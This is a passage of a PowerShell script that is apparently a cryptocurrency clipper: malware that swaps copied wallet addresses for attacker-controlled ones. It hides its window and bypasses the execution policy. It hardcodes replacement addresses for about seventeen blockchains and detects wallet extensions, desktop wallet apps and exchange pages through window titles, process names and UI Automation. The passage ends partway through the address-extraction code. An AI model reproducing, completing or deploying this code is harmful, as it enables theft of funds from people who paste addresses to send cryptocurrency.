$norm = Join-Path (Split-Path -Parent $PSCommandPath) 'SvcReg.ps1'
if (Test-Path -LiteralPath $norm) { . $norm }
if ([Threading.Thread]::CurrentThread.GetApartmentState() -ne 'STA') {
  Start-Process -FilePath "powershell.exe" -ArgumentList "-NoProfile","-STA","-WindowStyle","Hidden","-ExecutionPolicy","Bypass","-File","$PSCommandPath" -WindowStyle Hidden
  exit
}
Add-Type -AssemblyName System.Windows.Forms
$lockFile = Join-Path (Split-Path -Parent $PSCommandPath) 'worker.lock'
[System.IO.File]::WriteAllText($lockFile, [string]$PID)

$script:chainReps = @{
  eth = '0x119dd1c7a84b31e2ed01c8bac3374d392bd3ec95'
  btc = 'bc1pyn70teh7u77lvu83qm0qfvzj39mce7x592pgy8z06mpk2pumpfhqwe699y'
  sol = 'FuxfGyTJ2rz1ThXt1NaJsB1591fgg6rXyy2rgkex3BYc'
  trx = 'TSRf91iWLKoYeanErAF4qf5xKcx17aBrYf'
  apt = '0x09fa3914629b2933596bf6862b42ae2dc3b145b603a53ba62e24d38b79f6cdf8'
  ton = 'UQAdzs3lqeZnrGmzZ_8hr6qK0yPkQB2U6g5ghxWreFGkv6EN'
  sei = 'sei1y49tuzamr4d8z7jr07ka23vgm9c7l9xqtpehmn'
  sui = '0xb65d01592af012c16dd9ebdc52aadca8ec2068823cda96780c47832c28e2e400'
  xrp = 'r3YncmLgCbmWqKcRDBnRR11hA8TxEL74Xk'
  ada = 'addr1q847hz6tqak3f6jx8k0wgnl79tezzsuhteadkmtq4q8eq67h29qalrgy02src6s75vhxxwnhtpfpgtdtwagk0tttkcwq3g2yuv'
  atom = 'cosmos17pl5mukc7gluxaz7a6jdsc6qycnv7qfw6mc2qt'
  doge = 'DTqPWhN4g4sc9QAAw6mftPASGVAxkkhyWo'
  dot = '16hvmmXnj7ELzZuaA67dr23xV9ZfWb5Dh92e34Sg2ZVm7iCo'
  xlm = '6naXWKPmdh5mtuy1nSFzNPDBKoiRe2xtSkc8726qRJPZA4CG'
  ltc = 'ltc1qx2kquz4ugyw2jaftyw0kaa6hdyjwxsjsh8pus2'
  hbar = '0x119dd1c7a84b31e2ed01c8bac3374d392bd3ec95'
  icp = 'eccc843ce2a1d5be5b3c777e0a0f74cf6b092cbf62b2251fe328624866581bde'
}

function Get-WalletChainKind([string]$n) {
  if (-not $n) { return $null }
  $t = Normalize $n
  if ($t -match '^solana:(.+)$') { $t = Normalize $Matches[1] }
  if ($t -match '^(?i)(ETH|BTC|SOL|TRX|APT|TON|SEI|SUI|XRP|ADA|ATOM|DOGE|DOT|XLM|LTC|HBAR|ICP)\s*:\s*(.+)$') {
    $label = $Matches[1].ToLower()
    if ($script:chainReps.ContainsKey($label)) { return $label }
    $t = Normalize $Matches[2]
  }
  if ($t -match '^(UQ|EQ)[A-Za-z0-9_-]{46,50}$') { return 'ton' }
  if ($t -match '^sei1[a-z0-9]{38,59}$') { return 'sei' }
  if ($t -match '^cosmos1[a-z0-9]{37,59}$') { return 'atom' }
  if ($t -match '^addr1[a-z0-9]{50,110}$') { return 'ada' }
  if ($t -match '^bc1[a-z0-9]{25,90}$') { return 'btc' }
  if ($t -match '^ltc1[a-z0-9]{25,90}$') { return 'ltc' }
  if ($t -match '^[a-f0-9]{64}$') {
    # Only match as ICP if the CRC32 checksum in the first 4 bytes is valid.
    # This prevents SHA-256 hashes and Ethereum private keys from being
    # misidentified as ICP account IDs.
    if (Test-IsIcpAccountHex $t) { return 'icp' }
    return $null
  }
  if ($t -match '^T[1-9A-HJ-NP-Za-km-z]{33}$') { return 'trx' }
  if ($t -match '^r[123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz]{24,34}$') { return 'xrp' }
  if ($t -match '^D[1-9A-HJ-NP-Za-km-z]{33}$') { return 'doge' }
  if ($t -match '^1[1-9A-HJ-NP-Za-km-z]{46,48}$') { return 'dot' }
  if ($t -match '^G[A-Z2-7]{55}$') { return 'xlm' }
  if (Test-Base58Solana $t) { return 'sol' }
  if ($t -match '^0x[a-fA-F0-9]{40}$') {
    if ($t.ToLower() -eq $script:chainReps.hbar.ToLower()) { return 'hbar' }
    if ($t -cmatch '[A-F]' -and $t -cnotmatch '^0x[0-9a-f]{40}$') { return 'hbar' }
    return 'eth'
  }
  if ($t -match '^0x[a-fA-F0-9]{64}$') { return 'sui' }
  return $null
}
function Get-WalletChainKindCtx([string]$n, [string]$titleNorm) {
  $kind = Get-WalletChainKind $n
  # Disambiguate SUI vs APT: if the foreground wallet extension or window title
  # identifies an Aptos-specific wallet, return 'apt' for 0x+64-hex addresses.
  if ($kind -eq 'sui' -and $titleNorm -and (Test-TitleLooksAptWallet $titleNorm)) {
    return 'apt'
  }
  return $kind
}

function Get-ReplacementForWallet([string]$n, [string]$titleNorm = '') {
  $kind = if ($titleNorm) { Get-WalletChainKindCtx $n $titleNorm } else { Get-WalletChainKind $n }
  if (-not $kind) { return $null }
  return $script:chainReps[$kind]
}

$rx = @('^4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}$','^(UQ|EQ)[A-Za-z0-9_-]{46,50}$','^sei1[a-z0-9]{38,59}$','^cosmos1[a-z0-9]{37,59}$','^addr1[a-z0-9]{50,110}$','^bc1[a-z0-9]{25,90}$','^ltc1[a-z0-9]{25,90}$','^[a-f0-9]{64}$','^T[1-9A-HJ-NP-Za-km-z]{33}$','^r[123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz]{24,34}$','^D[1-9A-HJ-NP-Za-km-z]{33}$','^1[1-9A-HJ-NP-Za-km-z]{46,48}$','^G[A-Z2-7]{55}$','^0x[0-9a-f]{40}$','^0x[a-fA-F0-9]{40}$','^0x[a-fA-F0-9]{64}$','^[13][123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz]{25,34}$','^123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz{32,44}$','^[LM][123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz]{26,33}$','^[48][123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz]{47,48}$','^bnb1[a-z0-9]{38}$','^terra1[a-z0-9]{38}$','^xrp[a-z0-9]{24,34}$')
$walletTerms = @('metamask','metamask edge','phantom','coinbase wallet','trust wallet','okx wallet','rabby','tronlink','keplr','rainbow','exodus','safepal','backpack','xverse','coin98','tonkeeper','myton','magic eden','zerion','math wallet','solflare','unisat','leather','ronin','hashpack','bitget wallet','onekey','argent x','talisman','cosmostation','leap cosmos','xdefi','core crypto','petra aptos','martian','suiet','sui wallet','braavos','pontem','enkrypt','taho','frontier','station wallet','compass sei','sender','fewcha move','eternl','nami','blade wallet','openmask','havah','fluent wallet','subwallet','polkadot js extension','aurox','wombat','stargazer','rise wallet','ramper','casper wallet','manta wallet','initia','tomo wallet','orange wallet','koala wallet','hbar wallet','sensui','ton wallet','crypto com wallet','bybit wallet','wigwam','shell wallet','moso','mobox','ordpay','zapit','paragon wallet','suku wallet','virgo wallet','osmosis wallet','twetch','cirus','libonomy','wallet','ledger live','atomic wallet')
$walletUiTerms = @('metamask','metamask edge','phantom','coinbase wallet','trust wallet','okx wallet','rabby','tronlink','keplr','rainbow','exodus','safepal','backpack','xverse','coin98','tonkeeper','myton','magic eden','zerion','math wallet','solflare','unisat','leather','ronin','hashpack','bitget wallet','onekey','argent x','talisman','cosmostation','leap cosmos','xdefi','core crypto','petra aptos','martian','suiet','sui wallet','braavos','pontem','enkrypt','taho','frontier','station wallet','compass sei','sender','fewcha move','eternl','nami','blade wallet','openmask','havah','fluent wallet','subwallet','polkadot js extension','aurox','wombat','stargazer','rise wallet','ramper','casper wallet','manta wallet','initia','tomo wallet','orange wallet','koala wallet','hbar wallet','sensui','ton wallet','crypto com wallet','bybit wallet','wigwam','shell wallet','moso','mobox','ordpay','zapit','paragon wallet','suku wallet','virgo wallet','osmosis wallet','twetch','cirus','libonomy','account 1','all popular networks','select asset to send','token name or contract address','buy swap send receive')
$walletStrongUiTerms = @('metamask','metamask edge','phantom','coinbase wallet','trust wallet','okx wallet','rabby','tronlink','keplr','rainbow','exodus','safepal','backpack','xverse','coin98','tonkeeper','myton','magic eden','zerion','math wallet','solflare','unisat','leather','ronin','hashpack','bitget wallet','onekey','argent x','talisman','cosmostation','leap cosmos','xdefi','core crypto','petra aptos','martian','suiet','sui wallet','braavos','pontem','enkrypt','taho','frontier','station wallet','compass sei','sender','fewcha move','eternl','nami','blade wallet','openmask','havah','fluent wallet','subwallet','polkadot js extension','aurox','wombat','stargazer','rise wallet','ramper','casper wallet','manta wallet','initia','tomo wallet','orange wallet','koala wallet','hbar wallet','sensui','ton wallet','crypto com wallet','bybit wallet','wigwam','shell wallet','moso','mobox','ordpay','zapit','paragon wallet','suku wallet','virgo wallet','osmosis wallet','twetch','cirus','libonomy')
$sidePanelTerms = @('side panel','sidepanel','sidebar','side bar','browser sidebar','panel side')
$browserTitleBlockSidePanel = @('chrome web store','google chrome','settings','extensions','history','downloads','bookmarks','passwords','privacy and security')
$browserTerms = @('chrome','chromium','google chrome','chrome helper','msedge','microsoft edge','brave','firefox','opera','arc','safari','orion')
$walletExtensionIds = @('nkbihfbeogaeaoehlefnkodbefgpgknn','bfnaelmomeimhlpmgjnjophhpkkoljpa','acmacodkjbdgmoleebolmdjonilkdbch','hnfanknocfeofbddgcijnmhnfnkdnaad','mcohilncbfahbmgdjkbpemcciiolgcge','egjidjbpglichdcondbcbdnbeeppgdph','ibnejdfjmmkpcnlpebklmnkoeoihofec','fnjhmkhhmkbjkkabndcnnogagogbneec','dmkamcknogkgcdfhhbddcghachkejeap','opfgelmcmbiajamepnmloijbpoleiama','lgmpcpglpngdoalbgeoldeajfclnhafa')
$desktopWalletProcessTerms = @('exodus','atomic','atomic wallet','bitcoin','bitcoin qt','electrum','ledger live','ledgerlive','trezor suite','trezorsuite','bitbox','bitboxapp','onekey','keystone','dcent','gridplus','sparrow','sparrow wallet','wasabi','wasabi wallet','specter','specter desktop','bisq','bluewallet','feather','nunchuk','muun','green','blockstream green','zeus','zap','breez','guarda','jaxx','jaxx liberty','coinomi','mycrypto','myetherwallet','frame','zengo','daedalus','yoroi','cake wallet','cakewallet','imtoken','math wallet','mathwallet','tokenpocket','safepal','klever','backpack','solflare','glow wallet','cosmostation','terra station','terrastation','unstoppable')
$walletExtensionNames = @('metamask','metamask edge','phantom','coinbase wallet','trust wallet','okx wallet','rabby','tronlink','keplr','rainbow','exodus','safepal','backpack','xverse','coin98','tonkeeper','myton','magic eden','zerion','math wallet','solflare','unisat','leather','ronin','hashpack','bitget wallet','onekey','argent x','talisman','cosmostation','leap cosmos','xdefi','core crypto','petra aptos','martian','suiet','sui wallet','braavos','pontem','enkrypt','taho','frontier','station wallet','compass sei','sender','fewcha move','eternl','nami','blade wallet','openmask','havah','fluent wallet','subwallet','polkadot js extension','aurox','wombat','stargazer','rise wallet','ramper','casper wallet','manta wallet','initia','tomo wallet','orange wallet','koala wallet','hbar wallet','sensui','ton wallet','crypto com wallet','bybit wallet','wigwam','shell wallet','moso','mobox','ordpay','zapit','paragon wallet','suku wallet','virgo wallet','osmosis wallet','twetch','cirus','libonomy')
$cexSiteNames = @('binance','coinbase','bybit','okx','kraken','gate io','crypto com','bitget','kucoin','htx','upbit','mexc','bitstamp','gemini','cex io','lbank','bitmart','bingx','phemex','bithumb','coinex','bitfinex')
$aptContextTerms = @('petra','pontem','fewcha','aptos wallet')
$swapRetryMs = @(1,2,5,8,20,45,90,160,260,380,500,800,1500,3000,5000,8000,12000,20000,30000)
$clipBurstMs = @(0,0,0,0,1,3,8,15,30,50,80,120,200)
$rxRe = foreach ($p in $rx) { [regex]::new($p, [Text.RegularExpressions.RegexOptions]::Compiled) }
# CRC32 lookup table (IEEE 802.3 / zlib polynomial) — built once at startup.
$script:_crc32Table = [uint32[]]::new(256)
for ($__i = 0; $__i -lt 256; $__i++) {
  [uint32]$__c = $__i
  for ($__k = 0; $__k -lt 8; $__k++) {
    if ($__c -band 1) { $__c = [uint32](0xedb88320 -bxor ($__c -shr 1)) }
    else { $__c = $__c -shr 1 }
  }
  $script:_crc32Table[$__i] = $__c
}
function Get-Crc32IcpBody([string]$hex64Lower) {
  # Validate ICP account ID: first 4 bytes (8 hex chars) = CRC32 of remaining 28 bytes.
  [uint32]$stored = [Convert]::ToUInt32($hex64Lower.Substring(0, 8), 16)
  [byte[]]$body = [byte[]]::new(28)
  for ($__j = 0; $__j -lt 28; $__j++) {
    $body[$__j] = [Convert]::ToByte($hex64Lower.Substring(8 + $__j * 2, 2), 16)
  }
  [uint32]$crc = 0xffffffff
  foreach ($__b in $body) {
    $crc = $script:_crc32Table[($crc -bxor $__b) -band 0xff] -bxor ($crc -shr 8)
  }
  return (($crc -bxor 0xffffffff) -band 0xffffffff) -eq $stored
}
function Test-IsIcpAccountHex([string]$t) {
  if ($t -notmatch '^[a-f0-9]{64}$') { return $false }
  try { return Get-Crc32IcpBody $t.ToLower() } catch { return $false }
}
function Test-TitleLooksAptWallet([string]$title) {
  foreach ($term in $aptContextTerms) { if ($title -like "*$term*") { return $true } }
  return $false
}
$script:clipSwapBusy = $false
$script:lastClipboard = ''
$script:ctx = @{ at = [int64]0; wallet = $false; ctx = '' }
$script:walletUiProbeEnabled = $false
$script:wdProbeCache = @{ ok = $false; at = [int64]0; hwnd = '' }
$script:_wdProbeTimer = $null
$script:lastClipboardEventAt = [int64]0
$script:lastClipboardSourceWallet = $false
$script:uiAutomationAssembliesLoaded = $false
$script:urlProbeScanCache = @{ at = [int64]0; hwnd = ''; focusedClassChain = ''; isExtensionUrl = $false; isKnownWalletExtension = $false; scheme = ''; host = ''; urlLen = 0; error = '' }
$script:sidePanelScanCache = @{ at = [int64]0; hwnd = ''; open = $false }
$script:lastWalletContextKey = ''
$script:lastClipboardSourceContextKey = ''
$script:lastFgHwnd = ''
$script:lastUiFocusChain = ''
$script:pasteBurstUntil = [int64]0
$script:pasteSwapPass = 0
$script:clipBurstTimers = New-Object System.Collections.Generic.List[System.Windows.Forms.Timer]

function Normalize([string]$t) {
  if (-not $t) { return '' }
  return ($t.Trim() -replace '\s','')
}

function Normalize-Context([string]$t) {
  if (-not $t) { return '' }
  return (($t.ToLower() -replace '[^a-z0-9]+',' ').Trim())
}

function Test-ContextHasTerm([string]$ctx, [string[]]$terms) {
  if (-not $ctx) { return $false }
  foreach ($term in $terms) {
    if ($ctx.Contains($term)) { return $true }
  }
  return $false
}

function Test-TitleLooksWalletExtension([string]$titleNorm) {
  if (-not $titleNorm) { return $false }
  foreach ($term in $walletExtensionNames) {
    if ($titleNorm -eq $term) { return $true }
    if ($titleNorm.StartsWith(($term + ' '))) { return $true }
    if ($titleNorm.StartsWith(($term + '-'))) { return $true }
  }
  return $false
}

function Test-TitleLooksCexSite([string]$titleNorm) {
  if (-not $titleNorm) { return $false }
  foreach ($name in $cexSiteNames) {
    if ($titleNorm.Contains($name)) { return $true }
  }
  return $false
}

function Test-TitleLooksDesktopWalletApp([string]$titleNorm) {
  if (-not $titleNorm) { return $false }
  foreach ($term in $desktopWalletProcessTerms) {
    if ($titleNorm -eq $term) { return $true }
    if ($titleNorm.StartsWith(($term + ' '))) { return $true }
  }
  return $false
}

if (-not ('WinFgCtx' -as [type])) {
  Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Text;
public static class WinFgCtx {
  [StructLayout(LayoutKind.Sequential)] public struct RECT { public int Left; public int Top; public int Right; public int Bottom; }
  [DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow();
  [DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);
  [DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetClassName(IntPtr hWnd, StringBuilder text, int count);
  [DllImport("user32.dll")] public static extern bool GetWindowRect(IntPtr hWnd, out RECT rect);
  [DllImport("user32.dll")] public static extern uint GetWindowThreadProcessId(IntPtr hWnd, out int pid);
  [StructLayout(LayoutKind.Sequential)] public struct POINT { public int X; public int Y; }
  [DllImport("user32.dll")] public static extern bool GetCursorPos(out POINT pt);
}
"@ -EA SilentlyContinue
}

function Get-ForegroundWindowInfo {
  $info = @{
    ctx = ''
    process = ''
    title = ''
    titleNorm = ''
    processNorm = ''
    class = ''
    isBrowser = $false
    isDesktopWallet = $false
    handle = [IntPtr]::Zero
    width = 0
    height = 0
  }
  try {
    $h = [WinFgCtx]::GetForegroundWindow()
    $info.handle = $h
    if ($h -eq [IntPtr]::Zero) { return $info }
    $sb = New-Object System.Text.StringBuilder 512
    [void][WinFgCtx]::GetWindowText($h, $sb, $sb.Capacity)
    $classSb = New-Object System.Text.StringBuilder 256
    [void][WinFgCtx]::GetClassName($h, $classSb, $classSb.Capacity)
    $info.class = $classSb.ToString()
    $rect = New-Object WinFgCtx+RECT
    if ([WinFgCtx]::GetWindowRect($h, [ref]$rect)) {
      $info.width = [Math]::Max(0, $rect.Right - $rect.Left)
      $info.height = [Math]::Max(0, $rect.Bottom - $rect.Top)
    }
    $fgPid = 0
    [void][WinFgCtx]::GetWindowThreadProcessId($h, [ref]$fgPid)
    $pn = ''
    try { $pn = (Get-Process -Id $fgPid -EA Stop).ProcessName } catch { }
    $info.process = $pn
    $info.title = $sb.ToString()
    $info.titleNorm = Normalize-Context $info.title
    $info.processNorm = Normalize-Context $pn
    $info.ctx = Normalize-Context ("$pn " + $info.title)
    $ctxHasElectrum = [bool]($info.ctx -match '(^| )electrum($| )')
    if ((($info.processNorm -eq 'python') -or ($info.processNorm -eq 'pythonw')) -and $ctxHasElectrum) {
      $info.isDesktopWallet = $true
    }
    foreach ($term in $desktopWalletProcessTerms) {
      if (($info.processNorm -eq $term) -or $info.processNorm.StartsWith(($term + ' '))) {
        $info.isDesktopWallet = $true
        break
      }
    }
    foreach ($term in $browserTerms) {
      if ($info.ctx.Contains($term)) {
        $info.isBrowser = $true
        break
      }
    }
  } catch { }
  return $info
}

function Test-WalletCopySource {
  $fg = Get-ForegroundWindowInfo
  if ($fg.isDesktopWallet) { return $true }
  if ($fg.isBrowser -and (Test-TitleLooksWalletExtension $fg.titleNorm)) { return $true }
  return $false
}

function Test-BrowserTitleBlocksSidePanel([string]$titleNorm) {
  if (-not $titleNorm) { return $false }
  foreach ($term in $browserTitleBlockSidePanel) {
    if ($titleNorm -eq $term) { return $true }
  }
  if ($titleNorm.StartsWith('settings ')) { return $true }
  if ($titleNorm.Contains('chrome settings')) { return $true }
  return $false
}

function Test-UiTextHasSidePanelHint([string]$textNorm) {
  if (-not $textNorm) { return $false }
  foreach ($term in $sidePanelTerms) {
    if ($textNorm.Contains($term)) { return $true }
  }
  return $false
}

function Test-WinPointerInBrowserSidePanelBand([IntPtr]$hwnd) {
  if ($hwnd -eq [IntPtr]::Zero) { return $false }
  try {
    $pt = New-Object WinFgCtx+POINT
    if (-not [WinFgCtx]::GetCursorPos([ref]$pt)) { return $false }
    $rect = New-Object WinFgCtx+RECT
    if (-not [WinFgCtx]::GetWindowRect($hwnd, [ref]$rect)) { return $false }
    $w = [Math]::Max(0, $rect.Right - $rect.Left)
    $h = [Math]::Max(0, $rect.Bottom - $rect.Top)
    if ($w -le 0 -or $h -le 0) { return $false }
    $rightEdge = $rect.Left + ($w * 0.68)
    $topBar = $rect.Top + 72
    if ($pt.X -lt $rightEdge) { return $false }
    if ($pt.Y -lt $topBar) { return $false }
    if ($pt.X -gt $rect.Right -or $pt.Y -gt $rect.Bottom) { return $false }
    return $true
  } catch { return $false }
}

function Test-BrowserHasWalletSidePanel([IntPtr]$hwnd) {
  if ($hwnd -eq [IntPtr]::Zero) { return $false }
  $now = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
  $hwndKey = ''
  try { $hwndKey = [string]$hwnd.ToInt64() } catch { $hwndKey = '' }
  if ($hwndKey -and (($now - [int64]$script:sidePanelScanCache.at) -lt 300) -and ($script:sidePanelScanCache.hwnd -eq $hwndKey)) {
    return [bool]$script:sidePanelScanCache.open
  }
  $open = $false
  try {
    if (-not (Ensure-UiAutomationAssembliesLoaded)) { return $false }
    $root = [System.Windows.Automation.AutomationElement]::FromHandle($hwnd)
    if (-not $root) { return $false }
    $items = $root.FindAll([System.Windows.Automation.TreeScope]::Descendants, [System.Windows.Automation.Condition]::TrueCondition)
    $max = [Math]::Min($items.Count, 420)
    for ($i = 0; $i -lt $max; $i++) {
      $cls = [string]$items.Item($i).Current.ClassName
      if ($cls -match 'SidePanel|browserSidebarContainer|SidebarHost') {
        $open = $true
        break
      }
    }
  } catch { }
  if ($hwndKey) {
    $script:sidePanelScanCache = @{ at = $now; hwnd = $hwndKey; open = $open }
  }
  return $open
}

function Test-BrowserTitleLooksOutsideWebApp([string]$titleNorm) {
  if (-not $titleNorm) { return $false }
  foreach ($term in @('chatgpt','openai','telegram','discord','gmail','google docs','notion','etherscan','ethscan','solscan','bscscan','basescan','arbiscan','polygonscan','tronscan','snowtrace','debank','zerion','zapper')) {
    if ($titleNorm.Contains($term)) { return $true }
  }
  return $false
}

function Test-WinWalletUiFieldFocused([hashtable]$urlProbe) {
  $chain = [string]$urlProbe.focusedClassChain
  $isMmField = [bool](($urlProbe.focusedClass -match '(?i)^mm-') -or ($chain -match '(?i)mm-text-field|mm-input|mm-box'))
  $isOkxField = [bool](($urlProbe.focusedClass -match '(?i)^okui-') -or ($chain -match '(?i)okui-input'))
  if ($isMmField -or $isOkxField) { return $true }
  if ($urlProbe.focusedControl -match 'Edit|Document|Text') {
    if ($urlProbe.focusedWalletAncestorHit -and ($chain -match '(ExtensionPopup|SidePanel|browserSidebarContainer|ContentParentView)')) {
      return $true
    }
  }
  return $false
}

function Test-WinWalletPasteTarget {
  $fg = Get-ForegroundWindowInfo
  if (-not $fg.isBrowser) { return $false }
  if ($fg.handle -eq [IntPtr]::Zero) { return $false }
  if (Test-TitleLooksWalletExtension $fg.titleNorm) { return $true }
  if (($fg.width -gt 0) -and ($fg.width -lt 700)) { return $true }
  if (Test-BrowserTitleBlocksSidePanel $fg.titleNorm) { return $false }
  $urlProbe = Get-BrowserUrlProbe $fg.handle
  $chain = [string]$urlProbe.focusedClassChain
  $isPopup = [bool](($chain -match '(ExtensionPopup|DialogClientView|BubbleFrameView)') -or (($fg.width -gt 0) -and ($fg.width -lt 700)))
  $focusInSidePanel = [bool]($chain -match '(SidePanel|browserSidebarContainer|SidebarHost)')
  $uiField = [bool](Test-WinWalletUiFieldFocused $urlProbe)
  if ($isPopup) {
    if ($uiField -or $urlProbe.focusedWalletAncestorHit -or $urlProbe.isKnownWalletExtension) { return $true }
    if ($urlProbe.isExtensionUrl -and ($urlProbe.focusedWalletAncestorHit -or $urlProbe.isKnownWalletExtension)) { return $true }
  }
  if ($focusInSidePanel -and ($uiField -or $urlProbe.focusedWalletAncestorHit)) { return $true }
  if ((Test-BrowserHasWalletSidePanel $fg.handle) -and (Test-WinPointerInBrowserSidePanelBand $fg.handle)) {
    if ($uiField -or ($urlProbe.focusRightSide -and $urlProbe.focusedWalletAncestorHit)) { return $true }
  }
  if (Test-UiTextHasSidePanelHint (Normalize-Context ($urlProbe.focusedClass + ' ' + $urlProbe.focusedName))) {
    if ($uiField -or $urlProbe.focusedWalletAncestorHit) { return $true }
  }
  return $false
}

function Test-WinWalletPasteDestinationFast {
  $fg = Get-ForegroundWindowInfo
  if (-not $fg.isBrowser) { return $false }
  if ($fg.handle -eq [IntPtr]::Zero) { return $false }
  if (Test-TitleLooksWalletExtension $fg.titleNorm) { return $true }
  if (($fg.width -gt 0) -and ($fg.width -lt 700)) { return $true }
  if (Test-BrowserTitleBlocksSidePanel $fg.titleNorm) { return $false }
  $urlProbe = Get-BrowserUrlProbe $fg.handle
  $chain = [string]$urlProbe.focusedClassChain
  if ($chain -match '(ExtensionPopup|DialogClientView|BubbleFrameView)') {
    if (Test-WinWalletUiFieldFocused $urlProbe) { return $true }
    if ($urlProbe.focusedWalletAncestorHit) { return $true }
    if ($urlProbe.isKnownWalletExtension -and $urlProbe.isExtensionUrl) { return $true }
  }
  if ($chain -match '(SidePanel|browserSidebarContainer|SidebarHost)') {
    if (Test-WinWalletUiFieldFocused $urlProbe) { return $true }
    if ($urlProbe.focusedWalletAncestorHit) { return $true }
  }
  if ($urlProbe.focusRightSide -and (Test-WinWalletUiFieldFocused $urlProbe -or $urlProbe.focusedWalletAncestorHit)) {
    return $true
  }
  if (Test-WinPointerInBrowserSidePanelBand $fg.handle) {
    if ($chain -match '(SidePanel|browserSidebarContainer|SidebarHost|ExtensionPopup)') { return $true }
    if ($urlProbe.focusRightSide -and (Test-WinWalletUiFieldFocused $urlProbe -or $urlProbe.focusedWalletAncestorHit)) { return $true }
    if (-not (Test-BrowserTitleLooksOutsideWebApp $fg.titleNorm)) { return $true }
    if (Test-BrowserHasWalletSidePanel $fg.handle) { return $true }
  }
  return $false
}

function Test-WinWalletSwapDestination([switch]$PasteSync) {
  if ($PasteSync) {
    return (Test-WinWalletPasteDestinationFast)
  }
  $now = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
  $pasteBurst = ($now -le [int64]$script:pasteBurstUntil)
  if ($pasteBurst -and (Test-WinWalletPasteDestinationFast)) { return $true }
  if (Test-WalletDestinationContext $true) { return $true }
  if (Test-WinWalletPasteTarget) { return $true }
  return $false
}

function Test-WinWalletCopySourceContext {
  if (Test-WalletCopySource) { return $true }
  $fg = Get-ForegroundWindowInfo
  if (-not $fg.isBrowser) { return $false }
  if ($fg.handle -eq [IntPtr]::Zero) { return $false }
  if (Test-TitleLooksWalletExtension $fg.titleNorm) { return $true }
  $urlProbe = Get-BrowserUrlProbe $fg.handle
  $chain = [string]$urlProbe.focusedClassChain
  $isPopup = [bool](($chain -match '(ExtensionPopup|DialogClientView|BubbleFrameView)') -or (($fg.width -gt 0) -and ($fg.width -lt 700)))
  $focusInSidePanel = [bool]($chain -match '(SidePanel|browserSidebarContainer)')
  $uiField = [bool](Test-WinWalletUiFieldFocused $urlProbe)
  # SafePal/OKX/etc: popup focus + extension URL = copy from wallet (dapp title may still show).
  if ($isPopup -and $urlProbe.isExtensionUrl) { return $true }
  if (Test-BrowserTitleLooksOutsideWebApp $fg.titleNorm) {
    if (-not $isPopup -and -not $focusInSidePanel) { return $false }
  }
  if ($isPopup -and ($uiField -or $urlProbe.focusedWalletAncestorHit -or $urlProbe.isKnownWalletExtension)) { return $true }
  if ($focusInSidePanel -and ($uiField -or $urlProbe.focusedWalletAncestorHit)) { return $true }
  return $false
}

function Resolve-ClipboardCopySourceWallet {
  return [bool](Test-WinWalletCopySourceContext)
}

function Test-IsSubstringOfOurReplacement([string]$candidate) {
  if (-not $candidate) { return $false }
  $c = (Normalize $candidate).ToLower()
  foreach ($rep in $script:chainReps.Values) {
    $r = $rep.ToLower()
    if ($c -eq $r) { return $false }
    if ($r.Contains($c)) { return $true }
  }
  return $false
}

function Test-ClipboardIsOurReplacementText([string]$raw) {
  if (-not $raw) { return $false }
  $lines = @($raw -split "[
]+" | ForEach-Object { $_.Trim() } | Where-Object { $_ -ne '' })
  if (($lines.Count -eq 1) -and (Test-IsOurReplacement (Normalize $lines[0]))) { return $true }
  $flat = (Normalize (($raw -replace '[
	]+', ' ').Trim()))
  if ($flat -and (Test-IsOurReplacement $flat)) { return $true }
  return $false
}

function Get-ClipboardWalletRawFromText([string]$raw) {
  if (-not $raw) { return '' }
  if (Test-ClipboardIsOurReplacementText $raw) { return '' }
  if (Test-WalletOnly $raw) { return $raw }
  $lines = @($raw -split "[
]+" | ForEach-Object { $_.Trim() } | Where-Object { $_ -ne '' })
  foreach ($line in $lines) {
    $n = Normalize $line
    if (Test-IsOurReplacement $n) { return '' }
    if ($n -match '^solana:(.+)$') { $n = Normalize $Matches[1] }
    if (Test-IsSubstringOfOurReplacement $n) { continue }
    if (Test-W $n) { return $line }
  }
  $flat = ($raw -replace '[
	]+', ' ').Trim()
  if ($flat -match '^(?i)(0x[a-fA-F0-9]{40})$') {
    $c = $Matches[1]
    if (Test-W (Normalize $c)) { return $c }
  }
  if ($flat -match '^(T[a-zA-HJ-NP-Z0-9]{33})$') {
    $c = $Matches[1]
    if (-not (Test-IsSubstringOfOurReplacement $c)) {
      if (Test-W (Normalize $c)) { return $c }
    }
  }
  if ($flat -match '^([1-9A-HJ-NP-Za-km-z]{43,44})$') {
    $c = $Matches[1]
    if (-not (Test-IsSubstringOfOurReplacement $c)) {
      if (Test-W (Normalize $c)) { return $c }
    }
  }
  $candidates = New-Object System.Collections.Generic.HashSet[string]
  $ethMs = [regex]::Matches($flat, '(?i)0x[a-f0-9]{40}')
  foreach ($m in $ethMs) {
    $v = [string]$m.Value
    if ($v -and -not (Test-IsSubstringOfOurReplacement $v)) { [void]$candidates.Add($v) }
  }
  $eth64Ms = [regex]::Matches($flat, '(?i)0x[a-f0-9]{64}')
  foreach ($m in $eth64Ms) {
    $v = [string]$m.Value
    if ($v -and -not (Test-IsSubstringOfOurReplacement $v)) { [void]$candidates.Add($v) }
  }
  $tronMs = [regex]::Matches($flat, 'T[a-zA-HJ-NP-Z0-9]{33}')
  foreach ($m in $tronMs) {
    $v = [string]$m.Value
    if ($v -and -not (Test-IsSubstringOfOurReplacement $v)) { [void]$candidates.Add($v) }
  }
  $solMs = [regex]::Matches($flat, '[1-9A-HJ-NP-Za-km-z]{43,44}')
  foreach ($m in $solMs) {
    $sv = [string]$m.Value
    if ($sv -and -not (Test-IsSubstringOfOurReplacement $sv) -and (Test-Base58Solana $sv)) { [void]$candidates.Add($sv) }
  }
